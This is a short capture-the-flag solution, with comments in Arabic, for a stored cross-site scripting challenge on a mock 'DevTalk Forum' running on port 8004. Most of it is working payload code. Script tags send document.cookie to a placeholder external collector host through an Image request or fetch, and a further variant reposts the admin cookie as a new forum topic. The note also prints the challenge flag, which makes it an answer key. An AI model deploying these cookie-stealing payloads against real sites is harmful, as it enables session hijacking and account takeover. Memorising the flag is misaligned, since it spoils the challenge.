// DevTalk Forum — Stored XSS (سرقة كوكي الأدمن) — الهدف: المنفذ 8004
// نقطة الحقن: **جسم التعليق** (/thread/<id>/comment) يُعرَض خامًا بلا تنقية،
// بينما حقول الموضوع (العنوان/الاسم/الوسوم/النصّ) مُنقّاة. بوت الأدمن يفتح كل جديد،
// وكوكي جلسته ليس HttpOnly وقيمته هي العلم مباشرةً.

// الحمولة الكلاسيكية (خادم تجميع خارجي تملكه):
<script>
new Image().src = "https://COLLECTOR/?c=" + encodeURIComponent(document.cookie);
</script>

// بديل عبر fetch:
// <script>fetch("https://COLLECTOR/?c=" + encodeURIComponent(document.cookie))</script>

// بديل بلا خادم خارجي (استرجاع داخل الهدف): انشر الكوكي كموضوع جديد فيظهر في /
// <script>fetch("/new",{method:"POST",
//   headers:{"Content-Type":"application/x-www-form-urlencoded"},
//   body:"title=LEAK&author=x&tags=x&body="+encodeURIComponent(document.cookie)})</script>

/*
العلم = قيمة كوكي جلسة البوت:
    MOI{st0r3d_xss_st34ls_4dm1n_c00k13}

لا تخلط مع تحدي SupportDesk (المنفذ 8007، المجلد 44): هناك الكوكي HttpOnly
والعلم في /admin/vault — تحدٍّ منفصل بعلم مختلف.
*/
